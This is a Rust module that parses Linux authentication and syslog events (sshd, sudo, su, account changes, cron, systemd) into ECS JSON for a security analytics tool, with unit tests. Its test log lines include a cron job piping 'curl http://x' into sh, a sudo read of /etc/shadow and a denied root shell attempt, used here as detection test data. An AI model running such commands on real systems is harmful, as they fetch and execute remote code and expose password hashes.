//! Linux auth/syslog events: a port of `ala/parsers/linux.py` (sshd, sudo, su, account management, cron,
//! systemd). Lines for ALA's specialised parsers (DNS, firewall, auditd) and lines the fast path cannot
//! reproduce exactly are returned as `Outcome::Forward`, and ALA parses them itself.
//!
//! The event borrows its strings from the input line and is written straight to JSON, so a line costs a
//! few allocations; `tests/test_fastpath_diff.py` checks the result against ALA's Python parser.

use crate::ip::norm_ip;
use crate::json::Obj;
use crate::syslog::{parse_header, Header};
use regex::{Captures, Regex};
use std::borrow::Cow;
use std::sync::OnceLock;

pub enum Outcome {
    /// An ECS document (JSON text) for `POST /api/v1/ingest/ecs`.
    Ecs(String),
    /// Send the line unchanged to `POST /api/v1/ingest/syslog`.
    Forward,
    /// Blank line: nothing to send (ALA's ingest API drops blank lines too).
    Skip,
}

const MAX_MESSAGE: usize = 8192;
const PRIV_GROUPS: [&str; 9] = ["sudo", "wheel", "admin", "root", "adm", "docker", "lxd", "disk", "shadow"];

type S<'a> = Option<Cow<'a, str>>;

/// The fields ALA's Linux parser can set, by ECS path.
#[derive(Default)]
struct Event<'a> {
    service: Cow<'a, str>,                          // ala.service
    auth_method: Option<&'a str>,                   // ala.auth_method
    privileged_group: bool,                         // ala.privileged_group
    audit_service: bool,                            // ala.audit_service
    category: Option<&'static [&'static str]>,      // event.category
    typ: Option<&'static [&'static str]>,           // event.type
    action: S<'a>,                                  // event.action
    outcome: Option<&'static str>,                  // event.outcome
    reason: S<'a>,                                  // event.reason
    user_name: Option<&'a str>,
    user_effective: Option<&'a str>,
    user_target_name: Option<&'a str>,
    user_target_id: Option<&'a str>,
    group_name: Option<&'a str>,
    source_ip: Option<String>,
    source_port: Option<i64>,
    network_protocol: Option<&'static str>,
    process_name: Option<&'a str>,
    process_pid: Option<i64>,
    process_cmd: Option<&'a str>,
    process_exe: Option<&'a str>,
    process_cwd: Option<&'a str>,
    service_name: Option<&'a str>,
}

struct Rx {
    ssh_failed: Regex,
    ssh_accepted: Regex,
    ssh_invalid: Regex,
    ssh_maxauth: Regex,
    ssh_closed: Regex,
    pam_fail: Regex,
    pam_session: Regex,
    sudo: Regex,
    su_failed: Regex,
    su_ok: Regex,
    new_user: Regex,
    new_group: Regex,
    add_to_group: Regex,
    del_user: Regex,
    passwd: Regex,
    cron_cmd: Regex,
    crontab: Regex,
    kv: Regex,
    systemd: Regex,
}

fn rx() -> &'static Rx {
    static R: OnceLock<Rx> = OnceLock::new();
    R.get_or_init(|| {
        let r = crate::asciirx::rx;
        Rx {
            ssh_failed: r(r"^Failed (?P<method>\S+) for (?P<invalid>invalid user )?(?P<user>.*?) from (?P<ip>\S+) port (?P<port>\d+)"),
            ssh_accepted: r(r"^Accepted (?P<method>\S+) for (?P<user>\S+) from (?P<ip>\S+) port (?P<port>\d+)"),
            ssh_invalid: r(r"^Invalid user (?P<user>.*?) from (?P<ip>\S+)(?: port (?P<port>\d+))?"),
            ssh_maxauth: r(r"^error: maximum authentication attempts exceeded for (?:invalid user )?(?P<user>\S+) from (?P<ip>\S+) port (?P<port>\d+)"),
            ssh_closed: r(r"^(?:Disconnected from|Connection closed by|Received disconnect from)\s+(?:(?:invalid |authenticating )?user (?P<user>\S+) )?(?P<ip>[0-9a-fA-F:.]+)(?: port (?P<port>\d+))?"),
            pam_fail: r(r"pam_unix\((?P<svc>[^:]+):auth\): authentication failure;(?P<rest>.*)$"),
            pam_session: r(r"pam_unix\((?P<svc>[^:]+):session\): session (?P<what>opened|closed) for user (?P<user>[^\s(]+)(?:\(uid=\d+\))?(?: by (?P<by>[^\s(]*)(?:\(uid=(?P<uid>\d+)\))?)?"),
            sudo: r(r"^\s*(?P<user>\S+) : (?:(?P<fail>[^;]*?(?:incorrect password attempts?|NOT in sudoers|command not allowed|a password is required|not allowed to execute)[^;]*) ; )?TTY=(?P<tty>\S+) ; PWD=(?P<pwd>.*?) ; USER=(?P<runas>\S+) ;(?: GROUP=\S+ ;)?(?: ENV=.*? ;)?(?: COMMAND=(?P<cmd>.*))?$"),
            su_failed: r(r"^FAILED SU \(to (?P<runas>\S+)\) (?P<user>\S+) on (?P<tty>\S+)"),
            su_ok: r(r"^(?:Successful su for (?P<runas2>\S+) by (?P<user2>\S+)|\(to (?P<runas>\S+)\) (?P<user>\S+) on (?P<tty>\S+))"),
            new_user: r(r"new user: name=(?P<user>[^,]+), UID=(?P<uid>\d+)"),
            new_group: r(r"(?:new group: name=|group added to /etc/group: name=)(?P<group>[^,]+)"),
            add_to_group: r(r"add '(?P<user>[^']+)' to (?:shadow )?group '(?P<group>[^']+)'|user (?P<user2>\S+) added by \S+ to group (?P<group2>\S+)"),
            del_user: r(r"delete user '(?P<user>[^']+)'"),
            passwd: r(r"password changed for (?P<user>\S+)"),
            cron_cmd: r(r"^\((?P<user>[^)]+)\) CMD \((?P<cmd>.*)\)\s*$"),
            crontab: r(r"^\((?P<user>[^)]+)\) (?P<op>REPLACE|BEGIN EDIT|END EDIT|DELETE|LIST) \((?P<target>[^)]+)\)"),
            kv: r(r"(\w+)=(\S*)"),
            systemd: r(r"^(?P<what>Stopped|Started|Stopping|Starting|Created|Removed|Reloaded) (?P<unit>.+?)\.?$"),
        }
    })
}

fn g<'a>(m: &Captures<'a>, name: &str) -> Option<&'a str> {
    m.name(name).map(|x| x.as_str())
}

/// Python's `a or b`: an empty string counts as missing.
fn or<'a>(a: Option<&'a str>, b: Option<&'a str>) -> Option<&'a str> {
    match a {
        Some(s) if !s.is_empty() => Some(s),
        _ => b.filter(|s| !s.is_empty()),
    }
}

/// ALA's `set_if`: strip, and drop empty values and placeholders.
fn clean(v: Option<&str>) -> Option<&str> {
    let s = v?.trim();
    if matches!(s, "" | "-" | "N/A" | "n/a" | "(null)" | "%%1793") {
        None
    } else {
        Some(s)
    }
}

fn set_if<'a>(field: &mut Option<&'a str>, v: Option<&'a str>) {
    if let Some(s) = clean(v) {
        *field = Some(s);
    }
}

impl<'a> Event<'a> {
    fn set(&mut self, cat: &'static [&'static str], typ: &'static [&'static str], action: Cow<'a, str>, outcome: Option<&'static str>) {
        self.category = Some(cat);
        self.typ = Some(typ);
        self.action = Some(action);
        if outcome.is_some() {
            self.outcome = outcome;
        }
    }

    #[allow(clippy::too_many_arguments)]
    fn auth(&mut self, outcome: &'static str, action: &'static str, user: Option<&'a str>, ip: Option<&'a str>, port: Option<&'a str>, method: Option<&'a str>) {
        self.set(&["authentication"], &["start"], Cow::Borrowed(action), Some(outcome));
        set_if(&mut self.user_name, user);
        if let Some(nip) = norm_ip(ip) {
            self.source_ip = Some(nip);
            if let Some(p) = port.filter(|p| !p.is_empty() && p.bytes().all(|b| b.is_ascii_digit())) {
                if let Ok(n) = p.parse::<i64>() {
                    self.source_port = Some(n);
                }
            }
        }
        set_if(&mut self.auth_method, method);
    }
}

/// `dict(re.findall(r"(\w+)=(\S*)", rest)).get(key)`: the last occurrence wins.
fn kv<'a>(rest: &'a str, key: &str) -> Option<&'a str> {
    let mut found = None;
    for c in rx().kv.captures_iter(rest) {
        if c.get(1).map(|m| m.as_str()) == Some(key) {
            found = c.get(2).map(|m| m.as_str());
        }
    }
    found
}

fn sshd<'a>(ev: &mut Event<'a>, msg: &'a str) {
    let r = rx();
    ev.service = Cow::Borrowed("sshd");
    for (re, outcome, action, has_method) in [
        (&r.ssh_failed, "failure", "ssh-login-failed", true),
        (&r.ssh_accepted, "success", "ssh-login", true),
        (&r.ssh_maxauth, "failure", "ssh-max-auth-exceeded", false),
    ] {
        if let Some(m) = re.captures(msg) {
            ev.auth(outcome, action, g(&m, "user"), g(&m, "ip"), g(&m, "port"), if has_method { g(&m, "method") } else { None });
            if g(&m, "invalid").is_some_and(|s| !s.is_empty()) {
                ev.reason = Some(Cow::Borrowed("invalid user"));
            }
            ev.network_protocol = Some("ssh");
            return;
        }
    }
    if let Some(m) = r.ssh_invalid.captures(msg) {
        ev.auth("failure", "ssh-invalid-user", g(&m, "user"), g(&m, "ip"), g(&m, "port"), None);
        ev.reason = Some(Cow::Borrowed("invalid user"));
        return;
    }
    if let Some(m) = r.pam_fail.captures(msg) {
        let rest = g(&m, "rest").unwrap_or("");
        ev.auth("failure", "pam-auth-failed", or(kv(rest, "user"), None), or(kv(rest, "rhost"), None), None, None);
        return;
    }
    if let Some(m) = r.pam_session.captures(msg) {
        let opened = g(&m, "what") == Some("opened");
        ev.set(&["session"], if opened { &["start"] } else { &["end"] }, Cow::Borrowed(if opened { "session-opened" } else { "session-closed" }), Some("success"));
        set_if(&mut ev.user_name, g(&m, "user"));
        return;
    }
    if let Some(m) = r.ssh_closed.captures(msg) {
        ev.set(&["session"], &["end"], Cow::Borrowed("ssh-disconnected"), None);
        set_if(&mut ev.user_name, g(&m, "user"));
        if let Some(nip) = norm_ip(g(&m, "ip")) {
            ev.source_ip = Some(nip);
        }
    }
}

fn sudo<'a>(ev: &mut Event<'a>, msg: &'a str) {
    let r = rx();
    ev.service = Cow::Borrowed("sudo");
    if let Some(m) = r.sudo.captures(msg) {
        set_if(&mut ev.user_name, g(&m, "user"));
        set_if(&mut ev.user_effective, g(&m, "runas"));
        set_if(&mut ev.process_cwd, g(&m, "pwd"));
        if let Some(cmd) = g(&m, "cmd").filter(|c| !c.is_empty()) {
            let cmd = cmd.trim();
            let exe = cmd.split(' ').next().unwrap_or("");
            ev.process_cmd = Some(cmd);
            ev.process_exe = Some(exe);
            ev.process_name = Some(exe.rsplit('/').next().unwrap_or(""));
        }
        match g(&m, "fail").filter(|f| !f.is_empty()) {
            Some(fail) => {
                ev.set(&["authentication", "process"], &["start"], Cow::Borrowed("sudo-denied"), Some("failure"));
                ev.reason = Some(Cow::Borrowed(fail.trim()));
            }
            None => ev.set(&["process"], &["start"], Cow::Borrowed("sudo-command"), Some("success")),
        }
        return;
    }
    if let Some(m) = r.pam_fail.captures(msg) {
        let rest = g(&m, "rest").unwrap_or("");
        ev.auth("failure", "sudo-auth-failed", or(kv(rest, "ruser"), kv(rest, "logname")), None, None, None);
        set_if(&mut ev.user_effective, kv(rest, "user"));
        return;
    }
    if let Some(m) = r.pam_session.captures(msg) {
        let opened = g(&m, "what") == Some("opened");
        ev.set(&["session"], if opened { &["start"] } else { &["end"] }, Cow::Borrowed(if opened { "sudo-session-opened" } else { "sudo-session-closed" }), Some("success"));
        set_if(&mut ev.user_effective, g(&m, "user"));
        set_if(&mut ev.user_name, g(&m, "by"));
    }
}

fn su<'a>(ev: &mut Event<'a>, msg: &'a str) {
    let r = rx();
    ev.service = Cow::Borrowed("su");
    if let Some(m) = r.su_failed.captures(msg) {
        ev.auth("failure", "su-failed", g(&m, "user"), None, None, None);
        set_if(&mut ev.user_effective, g(&m, "runas"));
        return;
    }
    if let Some(m) = r.su_ok.captures(msg) {
        ev.auth("success", "su", or(g(&m, "user"), g(&m, "user2")), None, None, None);
        set_if(&mut ev.user_effective, or(g(&m, "runas"), g(&m, "runas2")));
        return;
    }
    if let Some(m) = r.pam_session.captures(msg) {
        if g(&m, "what") == Some("opened") {
            ev.set(&["session"], &["start"], Cow::Borrowed("su-session-opened"), Some("success"));
            set_if(&mut ev.user_effective, g(&m, "user"));
            set_if(&mut ev.user_name, g(&m, "by"));
            return;
        }
    }
    if let Some(m) = r.pam_fail.captures(msg) {
        let rest = g(&m, "rest").unwrap_or("");
        ev.auth("failure", "su-auth-failed", or(kv(rest, "ruser"), kv(rest, "logname")), None, None, None);
        set_if(&mut ev.user_effective, kv(rest, "user"));
    }
}

fn account<'a>(ev: &mut Event<'a>, msg: &'a str) {
    let r = rx();
    ev.service = Cow::Borrowed("auth");
    if let Some(m) = r.new_user.captures(msg) {
        ev.set(&["iam"], &["user", "creation"], Cow::Borrowed("user-account-created"), Some("success"));
        ev.user_target_name = Some(g(&m, "user").unwrap_or("").trim());
        ev.user_target_id = g(&m, "uid");
        return;
    }
    if let Some(m) = r.add_to_group.captures(msg) {
        let group = or(g(&m, "group"), g(&m, "group2"));
        ev.set(&["iam"], &["group", "change"], Cow::Borrowed("added-member-to-group"), Some("success"));
        ev.user_target_name = or(g(&m, "user"), g(&m, "user2"));
        ev.group_name = group;
        if group.is_some_and(|gr| PRIV_GROUPS.contains(&gr)) {
            ev.privileged_group = true;
        }
        return;
    }
    if let Some(m) = r.new_group.captures(msg) {
        ev.set(&["iam"], &["group", "creation"], Cow::Borrowed("group-created"), Some("success"));
        ev.group_name = Some(g(&m, "group").unwrap_or("").trim());
        return;
    }
    if let Some(m) = r.del_user.captures(msg) {
        ev.set(&["iam"], &["user", "deletion"], Cow::Borrowed("user-account-deleted"), Some("success"));
        ev.user_target_name = g(&m, "user");
        return;
    }
    if let Some(m) = r.passwd.captures(msg) {
        ev.set(&["iam"], &["user", "change"], Cow::Borrowed("password-changed"), Some("success"));
        ev.user_target_name = g(&m, "user");
    }
}

fn cron<'a>(ev: &mut Event<'a>, msg: &'a str) {
    let r = rx();
    ev.service = Cow::Borrowed("cron");
    if let Some(m) = r.cron_cmd.captures(msg) {
        ev.set(&["process"], &["start"], Cow::Borrowed("cron-job-executed"), Some("success"));
        ev.user_name = g(&m, "user");
        ev.process_cmd = g(&m, "cmd");
        return;
    }
    if let Some(m) = r.crontab.captures(msg) {
        let op = g(&m, "op").unwrap_or("").to_lowercase().replace(' ', "-");
        ev.set(&["configuration"], &["change"], Cow::Owned(format!("crontab-{op}")), Some("success"));
        ev.user_name = g(&m, "user");
        ev.user_target_name = g(&m, "target");
    }
}

fn systemd<'a>(ev: &mut Event<'a>, msg: &'a str) {
    ev.service = Cow::Borrowed("systemd");
    if let Some(m) = rx().systemd.captures(msg) {
        let unit = g(&m, "unit").unwrap_or("");
        ev.service_name = Some(unit);
        let action = match g(&m, "what").unwrap_or("") {
            "Stopped" => Cow::Borrowed("service-stopped"),
            "Stopping" => Cow::Borrowed("service-stopping"),
            "Started" => Cow::Borrowed("service-started"),
            "Starting" => Cow::Borrowed("service-starting"),
            other => Cow::Owned(format!("service-{}", other.to_lowercase())),
        };
        ev.set(&["configuration"], &["change"], action, None);
        if unit.to_lowercase().contains("audit") {
            ev.audit_service = true;
        }
    }
}

type Handler = for<'a> fn(&mut Event<'a>, &'a str);

fn handler_for(prog: &str) -> Option<Handler> {
    Some(match prog {
        "sshd" | "sshd-session" => sshd,
        "sudo" => sudo,
        "su" => su,
        "useradd" | "usermod" | "groupadd" | "userdel" | "passwd" | "chpasswd" | "gpasswd" | "groupmod" | "adduser" => account,
        "cron" | "crond" | "crontab" => cron,
        "systemd" => systemd,
        _ => return None,
    })
}

/// Only printable ASCII (and tab) takes the fast path: Python and Rust agree exactly on what `\s`, `\d`,
/// `strip()` and case-folding mean there. Anything else goes to ALA unparsed.
fn plain_ascii(line: &str) -> bool {
    line.bytes().all(|b| b == b'\t' || (0x20..=0x7e).contains(&b))
}

/// Python integers have no size limit; a run of 19+ digits might not fit an i64, so ALA parses such lines.
fn has_huge_number(line: &str) -> bool {
    let mut run = 0;
    for b in line.bytes() {
        run = if b.is_ascii_digit() { run + 1 } else { 0 };
        if run >= 19 {
            return true;
        }
    }
    false
}

/// Cisco (`%FAC-3-CODE: text`) and VMware ESXi lines: ALA has its own parsers for them (parsers/devices.py). This
/// accepts a little more than they do, because a line that is sent on unparsed is never wrong, only slower.
fn is_device_message(program: &str, prog: &str, msg: &str) -> bool {
    program.starts_with('%')
        || msg.starts_with('%')
        || matches!(
            prog,
            "hostd" | "vpxa" | "vobd" | "vmkernel" | "vmkwarning" | "vmauthd" | "esxishell" | "rhttpproxy" | "esxcli" | "vmsyslogd"
        )
        || (prog == "shell" && msg.starts_with('['))
}

pub fn parse_line(line: &str) -> Outcome {
    let line = line.trim_end_matches(['\r', '\n']);
    if line.trim().is_empty() {
        return Outcome::Skip;
    }
    if !plain_ascii(line) || has_huge_number(line) {
        return Outcome::Forward;
    }
    let Ok(hdr) = parse_header(line) else { return Outcome::Forward };
    let prog = hdr.program.to_ascii_lowercase();
    // ALA's syslog parser hands these to its DNS, firewall and auditd parsers
    if matches!(prog.as_str(), "named" | "unbound" | "dnsmasq" | "pdns_recursor" | "filterlog" | "audit" | "auditd" | "audispd")
        || (prog == "kernel" && hdr.msg.contains(" SRC=") && hdr.msg.contains(" DST="))
        || is_device_message(hdr.program, &prog, hdr.msg)
        || hdr.msg.starts_with("type=")
        || hdr.msg.get(..80).unwrap_or(hdr.msg).contains("msg=audit(")
    {
        return Outcome::Forward;
    }
    Outcome::Ecs(build(&hdr, &prog, line))
}

fn build(hdr: &Header<'_>, prog: &str, line: &str) -> String {
    let handler = handler_for(prog);
    let dataset = if handler.is_some() { "system.auth" } else { "system.syslog" };
    let mut ev = Event { service: Cow::Borrowed(if prog.is_empty() { "syslog" } else { prog }), ..Default::default() };
    set_if(&mut ev.process_name, Some(hdr.program));
    ev.process_pid = hdr.pid;
    let handler = handler.or(if prog.starts_with("sshd") { Some(sshd as Handler) } else { None });
    if let Some(h) = handler {
        h(&mut ev, hdr.msg);
    }
    if ev.category.is_none() {
        ev.set(&["host"], &["info"], Cow::Borrowed("syslog-message"), None);
    }
    let msg = if hdr.msg.len() > MAX_MESSAGE { &hdr.msg[..MAX_MESSAGE] } else { hdr.msg }; // ASCII: bytes == chars

    let mut out = String::with_capacity(line.len() * 2 + 512);
    let mut o = Obj::new(&mut out);
    o.str("@timestamp", hdr.ts); // ALA parses the raw syslog time itself (year and zone rules)
    o.obj("event").str("kind", "event").str("original", line).str("module", "system").str("dataset", dataset);
    o.list("category", ev.category.unwrap_or(&[])).list("type", ev.typ.unwrap_or(&[]));
    o.opt("action", ev.action.as_deref()).opt("outcome", ev.outcome).opt("reason", ev.reason.as_deref()).end();
    o.obj("ala").str("product", "linux").str("service", &ev.service).raw("category", "null"); // no Sigma category, as ALA's parser
    o.opt("auth_method", ev.auth_method);
    if ev.privileged_group {
        o.raw("privileged_group", "true");
    }
    if ev.audit_service {
        o.raw("audit_service", "true");
    }
    o.end();
    o.obj("host");
    if let Some(host) = hdr.host {
        o.str("name", host).str("hostname", host.split('.').next().unwrap_or(host));
    }
    o.obj("os").str("type", "linux").str("family", "linux").end().end();
    o.str("message", msg);
    if let Some(f) = &hdr.facility {
        o.obj("log").obj("syslog").obj("facility").str("name", f).end().obj("severity").opt("name", hdr.severity).end().end().end();
    }
    if ev.process_name.is_some() || ev.process_pid.is_some() || ev.process_cmd.is_some() || ev.process_cwd.is_some() {
        o.obj("process").opt("name", ev.process_name);
        if let Some(pid) = ev.process_pid {
            o.int("pid", pid);
        }
        o.opt("command_line", ev.process_cmd).opt("executable", ev.process_exe).opt("working_directory", ev.process_cwd).end();
    }
    if ev.user_name.is_some() || ev.user_effective.is_some() || ev.user_target_name.is_some() || ev.user_target_id.is_some() {
        o.obj("user").opt("name", ev.user_name);
        if let Some(e) = ev.user_effective {
            o.obj("effective").str("name", e).end();
        }
        if ev.user_target_name.is_some() || ev.user_target_id.is_some() {
            o.obj("target").opt("name", ev.user_target_name).opt("id", ev.user_target_id).end();
        }
        o.end();
    }
    if let Some(ip) = &ev.source_ip {
        o.obj("source").str("ip", ip);
        if let Some(p) = ev.source_port {
            o.int("port", p);
        }
        o.end();
    }
    if let Some(gr) = ev.group_name {
        o.obj("group").str("name", gr).end();
    }
    if let Some(p) = ev.network_protocol {
        o.obj("network").str("protocol", p).end();
    }
    if let Some(s) = ev.service_name {
        o.obj("service").str("name", s).end();
    }
    o.end();
    out
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::Value;

    fn ecs(line: &str) -> Value {
        match parse_line(line) {
            Outcome::Ecs(v) => serde_json::from_str(&v).expect("valid JSON"),
            _ => panic!("expected ECS for {line}"),
        }
    }

    #[test]
    fn ssh_failed_invalid_user() {
        let v = ecs("Nov 26 11:00:00 web-01 sshd[811]: Failed password for invalid user admin from 203.0.113.9 port 50122 ssh2");
        assert_eq!(v["event"]["action"], "ssh-login-failed");
        assert_eq!(v["event"]["outcome"], "failure");
        assert_eq!(v["event"]["reason"], "invalid user");
        assert_eq!(v["user"]["name"], "admin");
        assert_eq!(v["source"]["ip"], "203.0.113.9");
        assert_eq!(v["source"]["port"], 50122);
        assert_eq!(v["ala"]["auth_method"], "password");
        assert_eq!(v["event"]["dataset"], "system.auth");
        assert_eq!(v["host"]["hostname"], "web-01");
        assert!(v["ala"]["category"].is_null());
    }

    #[test]
    fn sudo_command_and_denied() {
        let v = ecs("Nov 26 11:00:00 web-01 sudo:    alice : TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=/usr/bin/cat /etc/shadow");
        assert_eq!(v["event"]["action"], "sudo-command");
        assert_eq!(v["process"]["name"], "cat");
        assert_eq!(v["user"]["effective"]["name"], "root");
        let v = ecs("Nov 26 11:00:00 web-01 sudo: mallory : user NOT in sudoers ; TTY=pts/1 ; PWD=/tmp ; USER=root ; COMMAND=/bin/sh");
        assert_eq!(v["event"]["action"], "sudo-denied");
        assert_eq!(v["event"]["reason"], "user NOT in sudoers");
    }

    #[test]
    fn accounts_cron_systemd() {
        let v = ecs("Nov 26 11:00:00 h usermod[5]: add 'eve' to group 'sudo'");
        assert_eq!(v["ala"]["privileged_group"], true);
        assert_eq!(v["group"]["name"], "sudo");
        let v = ecs("Nov 26 11:00:00 h CRON[77]: (root) CMD (curl http://x | sh)");
        assert_eq!(v["event"]["action"], "cron-job-executed");
        let v = ecs("Nov 26 11:00:00 h systemd[1]: Stopped Security Auditing Service.");
        assert_eq!(v["service"]["name"], "Security Auditing Service");
        assert_eq!(v["ala"]["audit_service"], true);
        let v = ecs("Nov 26 11:00:00 h kernel: hello \"quoted\" \\ back\tslash");
        assert_eq!(v["event"]["action"], "syslog-message");
        assert_eq!(v["message"], "hello \"quoted\" \\ back\tslash");
    }

    #[test]
    fn forwards_what_it_must_not_guess() {
        for line in [
            "Nov 26 11:00:00 ns1 named[1]: client 10.0.0.1#5353: query: evil.example IN A",
            "Nov 26 11:00:00 fw kernel: IN=eth0 OUT= SRC=1.2.3.4 DST=10.0.0.1 PROTO=TCP",
            "type=EXECVE msg=audit(1700000000.123:42): argc=2 a0=\"id\"",
            "Nov 26 11:00:00 h sshd[1]: Failed password for j\u{00f6}rg from 1.2.3.4 port 22 ssh2",
            "Nov 26 11:00:00 h sshd[1]: Failed password for a from 1.2.3.4 port 12345678901234567890 ssh2",
            "not syslog at all",
        ] {
            assert!(matches!(parse_line(line), Outcome::Forward), "{line}");
        }
        assert!(matches!(parse_line("   \r\n"), Outcome::Skip));
    }
}
